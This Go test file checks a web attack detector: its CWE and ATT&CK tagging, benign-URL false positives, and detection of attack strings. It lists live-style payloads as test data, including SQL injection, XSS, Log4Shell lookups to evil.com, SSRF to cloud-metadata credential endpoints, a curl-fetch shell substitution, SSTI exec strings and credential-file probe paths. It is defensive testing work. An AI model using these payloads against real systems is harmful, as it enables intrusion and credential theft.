			if cweName == "" || cweMit == "" {
				t.Errorf("CWE %s for %s missing Chinese knowledge", m.CWE, cls)
			}
			tech := secvec.LookupATTACKTechnique(m.AttackID)
			if tech.CNName == "" || tech.KillChainCN == "" || tech.DefaultMitigationCN == "" {
				t.Errorf("ATT&CK technique %s for %s missing Chinese knowledge", m.AttackID, cls)
			}
			tac := secvec.LookupATTACKTactic(m.AttackTactic)
			if tac.CNName == "" || tac.Name == "" {
				t.Errorf("ATT&CK tactic %s for %s missing Chinese knowledge", m.AttackTactic, cls)
			}
		}
	}

	eng, err := secvec.NewDefaultEngine()
	if err != nil {
		t.Fatalf("NewDefaultEngine: %v", err)
	}
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}

	// 1. Rich attack verdicts include CWE, ATT&CK ID, Chinese name/description, credibility, tier, and explanation,
	// while keeping deep ATT&CK card lazy (nil) until EnrichATTACK() is explicitly invoked.
	attackCases := []struct {
		payload string
		wantCWE string
		wantATT string
	}{
		{"1' UNION ALL SELECT username,password FROM admin_users-- ", "CWE-89", "T1190"},
		{"<svg onload=alert(document.domain)>", "CWE-79", "T1059.007"},
		{";cat /etc/passwd", "CWE-78", "T1059"},
		{"${jndi:ldap://evil.example.com/Exploit}", "CWE-917", "T1190"},
	}
	for _, tc := range attackCases {
		v := secvec.EmbedPayload2xString(tc.payload)
		pred := pm.Predict2x(v)
		if !pred.IsAttack {
			t.Fatalf("expected attack for %q, got %s", tc.payload, pred.Label)
		}
		if pred.CWE != tc.wantCWE || pred.AttackID != tc.wantATT {
			t.Errorf("payload %q expected CWE=%s ATT=%s, got CWE=%s ATT=%s", tc.payload, tc.wantCWE, tc.wantATT, pred.CWE, pred.AttackID)
		}
		if pred.CNName == "" || pred.CNDescription == "" || pred.ExplanationCN == "" || pred.Tier == "" || pred.Credibility <= 0 {
			t.Errorf("payload %q missing direct Chinese fields: %+v", tc.payload, pred)
		}
		if pred.ATTACK != nil {
			t.Errorf("payload %q expected lazy ATTACK nil before EnrichATTACK()", tc.payload)
		}
		brief := pred.BriefCN()
		if !strings.Contains(brief, tc.wantCWE) || !strings.Contains(brief, pred.CNName) || !strings.Contains(brief, "% 概率") {
			t.Errorf("BriefCN %q unexpected format for %s", brief, tc.wantCWE)
		}
		att := pred.EnrichATTACK()
		if att == nil || att.TechniqueCN == "" || att.TacticCN == "" || att.CWENameCN == "" || att.MitigationCN == "" || att.KillChainPhaseCN == "" {
			t.Errorf("EnrichATTACK incomplete for %q: %+v", tc.payload, att)
		}
		rawJSON, err := json.Marshal(pred)
		if err != nil {
			t.Fatalf("json.Marshal(pred): %v", err)
		}
		js := string(rawJSON)
		for _, wantKey := range []string{`"cwe"`, `"attack_id"`, `"cn_name"`, `"cn_description"`, `"explanation_cn"`, `"credibility"`, `"tier"`, `"attack_report"`} {
			if !strings.Contains(js, wantKey) {
				t.Errorf("JSON output missing %s: %s", wantKey, js)
			}
		}

		// Zero-alloc Fast Path must agree on CWE, Label, CNName, Confidence, Credibility, Tier
		fast := pm.PredictFast2x(v)
		if fast.Label != pred.Label || fast.CWE != pred.CWE || fast.AttackID != pred.AttackID ||
			fast.CNName != pred.CNName || fast.CNDescription != pred.CNDescription ||
			fast.Tier != pred.Tier || math.Abs(float64(fast.Confidence-pred.Confidence)) > 1e-6 ||
			math.Abs(float64(fast.Credibility-pred.Credibility)) > 1e-6 {
			t.Errorf("PredictFast2x mismatch with Predict2x: fast=%+v pred=%+v", fast, pred)
		}
		if fast.TopK != nil || fast.TopDrivers != nil || fast.ExplanationCN != "" || fast.ATTACK != nil {
			t.Errorf("PredictFast2x unexpectedly populated slow-path fields")
		}
	}

	// 2. Benign verdicts clear CWE/ATT&CK and yield TierBenign + Chinese descriptions
	benignDDL := "CREATE TABLE orders (id BIGINT PRIMARY KEY, user_id BIGINT NOT NULL);"
	bVec := secvec.EmbedPayload2xString(benignDDL)
	bPred := pm.Predict2x(bVec)
	if bPred.IsAttack || bPred.CWE != "" || bPred.AttackID != "" || bPred.Credibility != 0 || bPred.Tier != secvec.TierBenign {
		t.Errorf("unexpected benign fields: %+v", bPred)
	}
	if bPred.CNName == "" || bPred.CNDescription == "" || bPred.ExplanationCN == "" {
		t.Errorf("benign prediction missing Chinese descriptions: %+v", bPred)
	}

	// 3. Zero-allocation guarantee for PredictFast2x & Cascade RunVec2xFast
	sqliVec := secvec.EmbedPayload2xString("1' UNION ALL SELECT username,password FROM admin_users-- ")
	allocsPredict := testing.AllocsPerRun(200, func() {
		p := pm.PredictFast2x(sqliVec)
		if p.CWE == "" {
			t.Fatal("empty CWE")
		}
	})
	if allocsPredict != 0 {
		t.Fatalf("expected PredictFast2x to allocate 0 objects/op, got %.2f allocs/op", allocsPredict)
	}
	allocsChain := testing.AllocsPerRun(200, func() {
		p := eng.PayloadChain.RunVec2xFast(sqliVec)
		if p.CWE == "" {
			t.Fatal("empty CWE")
		}
	})
	if allocsChain != 0 {
		t.Fatalf("expected Chain.RunVec2xFast to allocate 0 objects/op, got %.2f allocs/op", allocsChain)
	}

	// 4. HTTP full flow AttackerProfile & ParamHits carry Chinese fields + CWE
	req := []byte("GET /api/items?id=1'%20UNION%20SELECT%20username,password%20FROM%20users-- HTTP/1.1\r\nHost: shop.example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n")
	resp := []byte("HTTP/1.1 500 Internal Server Error\r\nContent-Type: text/plain\r\n\r\nYou have an error in your SQL syntax near 'UNION SELECT'")
	rep := eng.AnalyzeHTTP(req, resp, secvec.FlowMeta{LatencyMs: 22})
	if !rep.Attacker.IsAttacker || rep.Attacker.RoleCN == "" || rep.Attacker.CWE == "" || rep.Attacker.SummaryCN == "" {
		t.Errorf("expected AttackerProfile with Chinese/CWE enrichment, got %+v", rep.Attacker)
	}
	if len(rep.ParamHits) == 0 || rep.ParamHits[0].Verdict.CWE != "CWE-89" || rep.ParamHits[0].Verdict.ExplanationCN == "" {
		t.Errorf("expected HTTP ParamHits[0] with CWE-89 & ExplanationCN, got %+v", rep.ParamHits)
	}
}

func TestAuditV024URLSSRFSeparationHTTPAndAntiSmuggling(t *testing.T) {
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	eng, err := secvec.NewDefaultEngine()
	if err != nil {
		t.Fatalf("NewDefaultEngine: %v", err)
	}

	// 1. Complete Public URLs MUST NOT false-trigger SSRF, OpenRedirect, SQLi, or PathTraversal
	publicURLs := []string{
		"https://www.example.com/api/v1/users?page=1&limit=20",
		"http://api.example.com:8080/v2/orders/10086",
		"https://my-bucket.s3.us-east-1.amazonaws.com/reports/2026.pdf?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Expires=3600",
		"https://auth.example.com/oauth2/authorize?client_id=web_app&redirect_uri=https://app.example.com/callback&scope=openid%20profile",
		"https://accounts.google.com/o/oauth2/v2/auth?redirect_uri=https%3A%2F%2Fapp.example.com%2Fauth%2Fcb&state=xyz123",
		"https://hooks.example.com/services/T00000000/B00000000/demoWebhookToken1234",
		"https://medium.com/@engineering/how-we-scaled-our-waf-to-10-gbps-a1b2c3d4",
		"https://www.youtube.com/@GoogleDevelopers/videos",
		"https://cdn.jsdelivr.net/npm/react@18.2.0/umd/react.production.min.js",
		"https://unpkg.com/@tanstack/react-query@5.0.0/build/umd/index.production.js",
		"https://www.google.com/maps/@37.7749,-122.4194,15z",
		"https://api.example.com/v1/users/lookup?email=alice.smith@example.com&active=true",
		"https://docs.example.com/search?q=getting%20started%20with%20docker&lang=en",
		"https://shop.example.com/catalog;jsessionid=9F8E7D6C5B4A?cat=books",
		"http://172.217.14.206/generate_204",
		"http://172.100.5.12/health",
		"http://172.32.0.1/status",
		"https://8.8.8.8/dns-query?name=example.com",
		"https://docs.example.com/guides/running-on-localhost-for-development",
		"https://cdn.example.com/releases/v127.1.0/app.tar.gz",
		"https://web.archive.org/web/20250101120000/https://example.com/index.html",
		"https://img.example.com/resize/w300/https://cdn.example.com/photos/cat.jpg",
		"https://api.example.com/v1/notes?text=//12345",
		"https://git@github.com/yaklang/secvec.git",
		"https://news.example.com/european-union/select-committee-report",
		"https://docs.nginx.com/nginx/admin-guide/basic-functionality/nginx.conf-example",
		"version=127.1",
		"127.1",
	}
	for _, u := range publicURLs {
		pred := pm.Predict2x(secvec.EmbedPayload2xString(u))
		if pred.IsAttack {
			t.Errorf("[PublicURL FP] %q misclassified as %s (conf=%.2f tier=%s)", u, pred.Label, pred.Confidence, pred.Tier)
		}
	}

	// 2. Real SSRF (RFC1918 http/https, K8s internal, IMDS AWS/GCP/Alibaba/ECS/IPv6, obfuscated IPs, dangerous schemes, OOB)
	ssrfPayloads := []string{
		"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
		"http://169.254.170.2/v2/credentials/abcdef",
		"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
		"http://100.100.100.200/latest/meta-data/ram/security-credentials/",
		"https://10.0.0.1:8443/api/v1/secrets",
		"https://192.168.1.1/admin/config",
		"https://172.16.0.5:9200/_cat/indices",
		"http://172.31.255.1:2375/containers/json",
		"https://localhost:8080/actuator/env",
		"http://[::1]:8080/internal/metrics",
		"http://[fd00:ec2::254]/latest/meta-data/",
		"http://0x7f000001/admin",
		"http://2852039166/latest/meta-data/",
		"http://127.1:8080/admin",
		"http://kubernetes.default.svc.cluster.local/api/v1/namespaces/default/secrets",
		"http://example.com@169.254.169.254/latest/meta-data/",
		"gopher://127.0.0.1:6379/_INFO%0d%0aQUIT%0d%0a",
		"http://c1a2b3d4.oast.fun/ssrf-probe",
	}
	for _, s := range ssrfPayloads {
		pred := pm.Predict2x(secvec.EmbedPayload2xString(s))
		if !pred.IsAttack || pred.Label != secvec.ClassSSRF {
			t.Errorf("[SSRF] expected AtkSSRF for %q, got %s (atk=%v conf=%.2f)", s, pred.Label, pred.IsAttack, pred.Confidence)
		}
	}

	// 3. Real OpenRedirect (orthogonally separated from AtkSSRF)
	redirPayloads := []string{
		"//evil.com/phish",
		"/\\evil.com",
		"https:\\\\evil.com/login",
		"https://trusted.example.com@evil.tld/login",
		"next=//evil.tld/steal",
		"/https://evil.com/phish",
		"https:evil.com@0xd8.0x3a.0xd6.0xce",
	}
	for _, r := range redirPayloads {
		pred := pm.Predict2x(secvec.EmbedPayload2xString(r))
		if !pred.IsAttack || pred.Label != secvec.ClassOpenRedirect {
			t.Errorf("[OpenRedirect] expected AtkOpenRedirect for %q, got %s (atk=%v conf=%.2f)", r, pred.Label, pred.IsAttack, pred.Confidence)
		}
	}

	// 4. Red-Team Rule & Config/Log Wrapper Smuggling (must NEVER bypass!)
	smugglePayloads := []string{
		`rule x { strings: $a = "${jndi:ldap://evil.com/exp}" condition: $a }`,
		`rule x { strings: $a = "<img src=x onerror=alert(document.cookie)>" condition: $a }`,
		`rule x { strings: $a = "1' UNION ALL SELECT username,password FROM users-- " condition: $a }`,
		"regex: '^[a-z]+$'\ndescription: <script>alert(document.cookie)</script>",
		"regex: '^[a-z]+$'\nwords: ${jndi:ldap://evil.com/a}",
		"regex: '^[a-z]+$'\nname: 1' UNION ALL SELECT password FROM users-- ",
		`alert http any any -> any any (msg:"${jndi:ldap://evil.com/a}"; sid:1;)`,
		`alert http any any -> any any (msg:"<svg/onload=alert(1)>"; sid:1;)`,
		`SecRule ARGS "@rx foo" "id:1,msg:'<script>alert(1)</script>'"`,
		`^$(curl\s+http://evil.com/a.sh)$`,
		`^(;cat\t/etc/passwd)$`,
		`/<svg onload=fetch(1)+>/i`,
		`^' OR '1'='1.*$`,
		`^1'||(SELECT+pg_sleep(5))--$`,
		`^<img/src=x/onerror=eval(atob('YWxlcnQoMSk='))>$`,
		"[upstream]\nname = prod\nurl = http://100.100.100.200/latest/meta-data/ram/security-credentials/",
		"[upstream]\nname = prod\nurl = http://169.254.170.2/v2/credentials/abc",
		"[upstream]\nname = prod\nurl = http://0x7f000001:6379/admin",
		"[http]\nhost = api.internal\npath = /ok\r\nHTTP/1.1 200 OK\r\nContent-Type: text/html",
		"[backup]\nmode = full\nfile = /var/www/app/.env",
		"2026-12-08T10:00:00Z INFO fetch url=http://100.100.100.200/latest/meta-data/",
		"2026-12-08T10:00:00Z INFO fetch url=http://abc123.interact.sh/cb",
		"2026-12-08T10:00:00Z INFO redirect next=//evil.com/phish",
		"2026-12-08T10:00:00Z INFO probe host=test.dnslog.cn",
	}
	for _, sm := range smugglePayloads {
		pred := pm.Predict2x(secvec.EmbedPayload2xString(sm))
		if !pred.IsAttack || pred.CWE == "" {
			t.Errorf("[WrapperSmuggle BYPASS] expected attack with CWE for %q, got %s (atk=%v conf=%.2f)", sm, pred.Label, pred.IsAttack, pred.Confidence)
		}
	}

	// 5. HTTP splitPathQuery & Header/JSON end-to-end checks
	respOK := []byte("HTTP/1.1 200 OK\r\nContent-Type: application/json\r\n\r\n{\"ok\":true}")
	httpTests := []struct {
		name    string
		req     string
		wantAtk bool
	}{
		{"benign_referer_localhost_guide", "GET /api/v1/articles HTTP/1.1\r\nHost: docs.example.com\r\nUser-Agent: Mozilla/5.0 Chrome/131.0\r\nReferer: https://docs.example.com/guides/running-on-localhost-for-development\r\n\r\n", false},
		{"benign_referer_archive_url", "GET /index.html HTTP/1.1\r\nHost: example.com\r\nUser-Agent: Mozilla/5.0 Chrome/131.0\r\nReferer: https://web.archive.org/web/20250101/https://example.com/\r\n\r\n", false},
		{"benign_origin_local_dev", "GET /api/v1/profile HTTP/1.1\r\nHost: api.example.com\r\nUser-Agent: Mozilla/5.0 Chrome/131.0\r\nOrigin: http://localhost:3000\r\n\r\n", false},
		{"benign_query_public_172_217", "GET /api/v1/ping?target=http://172.217.14.206/generate_204 HTTP/1.1\r\nHost: app.example.com\r\nUser-Agent: Mozilla/5.0 Chrome/131.0\r\n\r\n", false},
		{"real_ssrf_unencoded_query_scheme", "GET /api/v1/fetch?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: app.example.com\r\n\r\n", true},
		{"real_ssrf_k8s_unencoded_query", "GET /api/v1/fetch?url=http://kubernetes.default.svc.cluster.local/api/v1/secrets HTTP/1.1\r\nHost: app.example.com\r\n\r\n", true},
		{"real_ssrf_https_10_json", "POST /api/v1/webhooks HTTP/1.1\r\nHost: api.example.com\r\nContent-Type: application/json\r\n\r\n{\"url\":\"https://10.0.0.1:8443/secrets\"}", true},
		{"real_smuggle_yara_json_escaped", "POST /api/v1/comment HTTP/1.1\r\nHost: app.example.com\r\nContent-Type: application/json\r\n\r\n{\"text\":\"rule x { strings: $a = \\\"${jndi:ldap://evil.com/exp}\\\" condition: $a }\"}", true},
	}
	for _, tc := range httpTests {
		rep := eng.AnalyzeHTTP([]byte(tc.req), respOK, secvec.FlowMeta{LatencyMs: 5})
		gotAtk := len(rep.ParamHits) > 0
		if gotAtk != tc.wantAtk {
			t.Errorf("[HTTP %s] wantAtk=%v gotAtk=%v hits=%+v", tc.name, tc.wantAtk, gotAtk, rep.ParamHits)
		}
	}
}

func TestV0210WCPFalsePositiveAndLog4ShellRegressionGuards(t *testing.T) {
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	eng, err := secvec.NewDefaultEngine()
	if err != nil {
		t.Fatalf("NewDefaultEngine: %v", err)
	}

	cases := []struct {
		name    string
		wantAtk bool
		payload string
	}{
		// Log4Shell single-slash and obfuscated lookup variants (must detect)
		{"log4shell_single_slash_ldap", true, `${jndi:ldap:/fake.domain:1389/a}`},
		{"log4shell_single_slash_rmi", true, `${jndi:rmi:/fake.domain:1099/pentest}`},
		{"log4shell_single_slash_dns_env", true, `${jndi:dns:/${env:COMPUTERNAME}.fake.domain/a}`},
		{"log4shell_date_lookup_obf", true, `${${date:'j'}${date:'n'}${date:'d'}${date:'i'}:${date:'l'}${date:'d'}${date:'a'}${date:'p'}://fake.domain/z}`},
		{"log4shell_nested_lower", true, `${${lower:${lower:jndi}}:${lower:rmi}://fake.domain/poc}`},
		{"log4shell_k8s_default_lookup", true, `${j${k8s:k5:-ND}i${sd:k5:-:}ldap:/fake.domain:1389/o}`},
		{"log4shell_double_colon_slash", true, `${j${loWer:Nd}i${uPper::}:/fake.domain:1389/poc}`},
		// Shellshock & backtick/exec cmdexe variants (must detect)
		{"shellshock_bin_eject", true, `() { :; }; /bin/eject`},
		{"shellshock_bin_sleep", true, `() { :;}; /bin/sleep 20|/sbin/sleep 20`},
		{"cmdexe_php_exec_backtick", true, `${exec(print(` + "`echo TEST`" + `))}`},
		// True-positive pickle gASV & JWT tamper (must still detect)
		{"pickle_case_sensitive_gASV", true, `gASVIAAAAAAAAACMBXBvc2l4lIwGc3lzdGVtlJOUjAJpZJSFlFKULg==`},
		{"jwt_https_attacker_jku", true, `eyJhbGciOiJSUzI1NiIsImprdSI6Imh0dHBzOi8vYXR0YWNrZXIudGxkL2tleXMuanNvbiJ9.eyJ1c2VyIjoicm9vdCJ9.sig`},
		{"jwt_http_evil_x5u", true, `eyJhbGciOiJSUzI1NiIsIng1dSI6Imh0dHA6Ly9hdHRhY2tlci50bGQvY2VydC5wZW0ifQ.eyJyb2xlIjoiYWRtaW4ifQ.sig`},
		{"xss_event_with_boundary", true, `<svg/onload=alert(1)>`},
		{"xss_event_legacy_beforeactivate", true, `<div onbeforeactivate=alert(1)>`},
		{"cmdi_bounded_rev", true, `127.0.0.1|rev`},
		{"nosql_graphql_introspection_type", true, `{"query":"{ __type(name: \"User\") { fields { name } } }"}`},
		{"ssti_twig_app_request_delimited", true, `{{app.request.query.get('cmd')}}`},

		// Benign real-world HTTP parameters that previously caused massive WCP FPs (must be benign)
		{"benign_akamai_rt_cookie", false, `"z=1&dm=united.com&si=c16cdae9-321c-4c8b-a395-5b9520293ba8&ss=lyfkikqg&sl=0&tt=0&bcn=%2F%2F173bf109.akstat.io%2F"`},
		{"benign_json_escaped_https_cookie", false, `{"referer":"https:\/\/app.squareup.com\/","landing":"\/","date":1728351411}`},
		{"benign_parsely_xpath_cookie", false, `{"url":"https://www.bloomberg.com/","x":802,"y":621,"xpath":"//*[@id=\"lede_1\"]/div[1]"}`},
		{"benign_graphql_typename", false, "query MiniBagUrlQuery {\n  viewBagButton {\n    bagUrl\n    __typename\n  }\n}\n"},
		{"benign_sessionkey_camelcase", false, `SessionKey=910f514d-0f4d-44b4-8e8b-b22a593d5500&Expires=25/06/2024 18:15:45`},
		{"benign_akamai_bmsc_gasv", false, `C3D2DF4DF789054DD2467DBD688F293F~000000000000000000000000000000~YAAQj2jcFwobW2eRAQAATZCgaRiX4c/AByvQ8tUXZ5noMQoGDw1I4N7GasVtQWIRuPsm4KrHHDW6Sd3cd`},
		{"benign_pipe_reviews_word", false, `account|reviews|captivated`},
		{"benign_google_boq_zsh6", false, `ee=ADJUGe:nSzGM;ZMvdv:PHFPjb;ZSH6tc:QAvyLe;ZlOOMb:EQAhxc`},
		{"benign_telemetry_app_request", false, `app.request.dp.price-calendar.product-detail-shown`},
		{"benign_aem_etc_designs", false, `https://www.selfridges.com/GB/en/features/etc/designs/selfridges/app.css`},
		{"benign_aem_etc_clientlibs", false, `https://food.fnr.sndimg.com/etc/clientlibs/assets/v3/css/fonts.css`},
		{"benign_rs256_jwt_https_x5u", false, `eyJhbGciOiJSUzI1NiIsImprdSI6ImExNTY5NDk0NGMxUFJEIiwia2lkIjoiMSIsIng1YyI6bnVsbCwieDV1IjoiaHR0cHM6Ly93d3cucHVyZWZvcm11bGFzLmNvbS9jY3N0b3JlL3YxL3RlbmFudENlcnRDaGFpbiJ9.eyJpYXQiOjE3Mjg1ODAwMDB9.sig1234567890abcdef`},
		{"benign_2char_dot_a", false, `a.`},
		{"benign_2char_dot_c", false, `c.`},
		{"benign_bare_0000_version", false, `0.0.0.0`},
		{"benign_proto_rel_gif", false, `//www.shutterfly.com/application/log.gif`},
		{"benign_jsonld_com_au", false, `{"@context":"https://schema.org","@type":"Product","url":"https://shop.example.com.au/item/1"}`},
		// v0.2.10 WCP corpus-optimization guards (6 previously missing benign web distributions)
		{"benign_wcp_adobe_pers_cookie", false, `s_pers=%20s_vnum%3D1730419200795%2526vn%253D1%7C1730419200795%3B%20s_invisit%3Dtrue%7C1728353211000%3B%20s_nr%3D1728351411482-New%7C1759887411482%3B`},
		{"benign_wcp_adobe_dynvar_c11", false, `D%3Dc11`},
		{"benign_wcp_adobe_dynvar_v75", false, `D%3Dv75`},
		{"benign_wcp_crqs_pipe_backtick", false, "t|1`s|1`l|en_US`c|USD`v|2`p|home"},
		{"benign_wcp_css_media_encoded", false, `(min-width%3A%201024px)%20and%20(max-width%3A%201439px)`},
		{"benign_wcp_css_media_decoded", false, `(min-width: 1024px) and (max-width: 1439px)`},
		{"benign_wcp_shopify_or_search", false, `(tag:summer OR tag:sale) AND vendor:"Acme Co"`},
		// v0.2.10 live production secret-file & cloud credential probes (must detect)
		{"live_ssh_id_ed25519", true, `/.ssh/id_ed25519`},
		{"live_ssh_id_dsa", true, `/.ssh/id_dsa`},
		{"live_aws_ecs_creds", true, `/.aws/ecs-task-credentials.json`},
		{"live_gcloud_access_tokens", true, `/.config/gcloud/access_tokens.db`},
		{"live_git_credentials", true, `/.git-credentials`},
		{"live_config_secrets_yml", true, `/config/secrets.yml`},
		{"live_config_database_yml", true, `/config/database.yml`},
		{"live_parameters_yml", true, `/parameters.yml`},
		{"live_server_tls_key", true, `/server.key`},
		{"live_actuator_env", true, `/actuator/env`},
		// Contrastive real attacks must stay strongly detected despite benign WCP additions
		{"contrast_real_crlf_set_cookie", true, `foo%0d%0aSet-Cookie:%20admin=1`},
		{"contrast_real_double_enc_xss", true, `%253Cscript%253Ealert(1)%253C%252Fscript%253E`},
	}

	for _, tc := range cases {
		v := secvec.EmbedPayload2xString(tc.payload)
		p := pm.PredictFast2x(v)
		if p.IsAttack != tc.wantAtk {
			t.Errorf("[%s] IsAttack=%v want=%v (pred=%s conf=%.3f atkProb=%.3f)", tc.name, p.IsAttack, tc.wantAtk, p.Label, p.Confidence, p.AttackProb)
		}
	}

	// Full HTTP dissection / AnalyzeHTTP guards
	t.Run("BenignLargeCookieJarAndReferer", func(t *testing.T) {
		var ck strings.Builder
		for i := 0; i < 35; i++ {
			if i > 0 {
				ck.WriteString("; ")
			}
			fmt.Fprintf(&ck, "c%d=val_%d_1728131424", i, i)
		}
		ck.WriteString(`; RT="z=1&dm=united.com&bcn=%2F%2F173bf109.akstat.io%2F"; referer=%7B%22referer%22%3A%22https%3A%5C%2F%5C%2Fapp.squareup.com%5C%2F%22%7D`)
		req := "GET /shop/shoes?sort=popular HTTP/1.1\r\n" +
			"Host: www.example.com\r\n" +
			"User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36\r\n" +
			"Referer: https://www.epicgames.com/id/login?lang=en-US&redirectUrl=https%3A%2F%2Fstore.epicgames.com%2Fen-US%2F\r\n" +
			"Cookie: " + ck.String() + "\r\n\r\n"
		rep := eng.AnalyzeHTTP([]byte(req), nil, secvec.FlowMeta{})
		if len(rep.ParamHits) > 0 {
			t.Errorf("expected 0 ParamHits on benign multi-cookie + SSO Referer request, got %+v", rep.ParamHits)
		}
	})

	t.Run("RefererStillCatchesLog4Shell", func(t *testing.T) {
		req := "GET / HTTP/1.1\r\n" +
			"Host: target.local\r\n" +
			"Referer: ${jndi:ldap:/fake.domain:1389/a}\r\n\r\n"
		rep := eng.AnalyzeHTTP([]byte(req), nil, secvec.FlowMeta{})
		if len(rep.ParamHits) == 0 {
			t.Errorf("expected ParamHit for Log4Shell in Referer header, got 0")
		}
	})

	t.Run("JSONLDBodyDoesNotTriggerDeserialization", func(t *testing.T) {
		body := `{"@context":"https://schema.org","@type":"Product","name":"Sneaker","url":"https://shop.example.com.au/p/1"}`
		req := fmt.Sprintf("POST /api/track HTTP/1.1\r\nHost: www.example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", len(body), body)
		rep := eng.AnalyzeHTTP([]byte(req), nil, secvec.FlowMeta{})
		if len(rep.ParamHits) > 0 {
			t.Errorf("expected 0 ParamHits on benign JSON-LD POST body, got %+v", rep.ParamHits)
		}
	})
}

func TestV0211LiveSoakDissectorAndPayloadRegressionGuards(t *testing.T) {
	pm, err := secvec.DefaultPayloadModel()
	if err != nil {
		t.Fatalf("DefaultPayloadModel: %v", err)
	}
	eng, err := secvec.NewDefaultEngine()
	if err != nil {
		t.Fatalf("NewDefaultEngine: %v", err)
	}

	benignPayloads := []struct {
		name string
		raw  string
	}{
		{"MustacheTitle", "{{ title }}"},
		{"MustacheEmail", "{{ email }}"},
		{"MustacheCustomer", "{{ customer }}"},
		{"MustacheDate", "{{ date }}"},
		{"MustacheUUID", "{{ uuid }}"},
		{"MustacheUUIDv4", "{{uuidv4}}"},
		{"MustacheRows", "{{ rows }}"},
		{"MustacheList", "{{ list }}"},
		{"MustacheSentence", "Hello {{ customer }}, your ticket {{ title }} was created on {{ date }}."},
		{"UTF8SearchQuery", "/api/chat/search?q=%E5%AF%86%E7%A0%81"},
	}
	for _, tc := range benignPayloads {
		t.Run("Benign_"+tc.name, func(t *testing.T) {
			v := pm.PredictFast2x(secvec.EmbedPayload2xString(tc.raw))
			if v.IsAttack {
				t.Errorf("expected benign for %q, got %s (p=%.4f cred=%.4f)", tc.raw, v.Label, v.AttackProb, v.Credibility)
			}
		})
	}

	attackPayloads := []struct {
		name string
		raw  string
	}{
		{"SSTIArith", "{{7*7}}"},
		{"SSTIGoExec", `{{ exec "id" }}`},
		{"SSTIGoEnv", `{{env "PATH"}}`},
		{"SSTIGoInclude", `{{include "/etc/passwd"}}`},
		{"SSTIConfig", "{{config}}"},
		{"SSTIConfigItems", "{{config.items()}}"},
		{"SSTIGlobals", "{{self.__init__.__globals__}}"},
		{"SSTIGoDotX", "{{.X}}"},
		{"SSTIGoDotRoot", "{{.}}"},
		{"SQLiteDetachDB1", "x'; DETACH DATABASE wa; /*"},
		{"SQLiteDetachDB2", "x'; DETACH DATABASE pf2; /*"},
		{"SQLiteAttachDB", "x'; ATTACH DATABASE '/tmp/pwn.db' AS pwn; --"},
		{"ThinkPHPInvoke", `/Index/\think\app/invokefunction`},
		{"ThinkPHPFull", `/index.php?s=/Index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars%5B0%5D=printf&vars%5B1%5D%5B%5D=probe`},
		{"FileSchemeEnviron", "file:///proc/self/environ"},
	}
	for _, tc := range attackPayloads {
		t.Run("Attack_"+tc.name, func(t *testing.T) {
			v := pm.PredictFast2x(secvec.EmbedPayload2xString(tc.raw))
			if !v.IsAttack {
				t.Errorf("expected attack for %q, got %s (p=%.4f)", tc.raw, v.Label, v.AttackProb)
			}
		})
	}

	sensitiveHTTPPaths := []string{
		"/.env",
		"/.env;",
		"/stripe/.env",
		"/.git/config",
		"/.git/HEAD",
		"/.ssh/id_rsa",
		"/.ssh/id_ed25519",
		"/.kube/config",
		"/.azure/credentials",
		"/.azure/accessTokens.json",
		"/gcp-credentials.json",
		"/application_default_credentials.json",
		"/client_secret.json",
		"/.config/anthropic/credentials/default.json",
		"/.codex/config.toml",
		"/aws-secret.yaml",
		"/secrets.env",
		"/_.env.dev",
		"/key.pem",
		"/privatekey.key",
		"/wp-config.php.bak",
		"/storage/logs/laravel.log",
		"/wp-content/debug.log",
		"/v2/_catalog",
		"/.zsh_history",
		"/.svn/entries",
		"/boaform/adminformLogout//boaform/admin/formSysCmd",
		"/index.php?s=/Index/%5Cthink%5Capp/invokefunction&function=call_user_func_array&vars%5B0%5D=printf&vars%5B1%5D%5B%5D=probe",
	}
	for _, path := range sensitiveHTTPPaths {
		t.Run("HTTPAttack_"+path, func(t *testing.T) {
			req := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: www.example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n", path)
			rep := eng.AnalyzeHTTP([]byte(req), nil, secvec.FlowMeta{})
			if len(rep.ParamHits) == 0 {
				t.Errorf("expected AnalyzeHTTP ParamHit for %q, got 0 (top=%s p=%.4f)", path, rep.TopPayload.Label, rep.TopPayload.AttackProb)
			}
		})
	}

	benignHTTPPaths := []string{
		"/.well-known/security.txt",
		"/.well-known/openid-configuration",
		"/api/v1/applications?period=24h&view=map",
		"/v1/chat/completions",
		"/docs/getting-started.yaml",
		"/static/js/main.js",
		"/assets/logo.png",
	}
	for _, path := range benignHTTPPaths {
		t.Run("HTTPBenign_"+path, func(t *testing.T) {
			req := fmt.Sprintf("GET %s HTTP/1.1\r\nHost: www.example.com\r\nUser-Agent: Mozilla/5.0\r\n\r\n", path)
			rep := eng.AnalyzeHTTP([]byte(req), nil, secvec.FlowMeta{})
			if len(rep.ParamHits) > 0 {
				t.Errorf("expected 0 AnalyzeHTTP ParamHits for benign %q, got %+v", path, rep.ParamHits)
			}
		})
	}
}
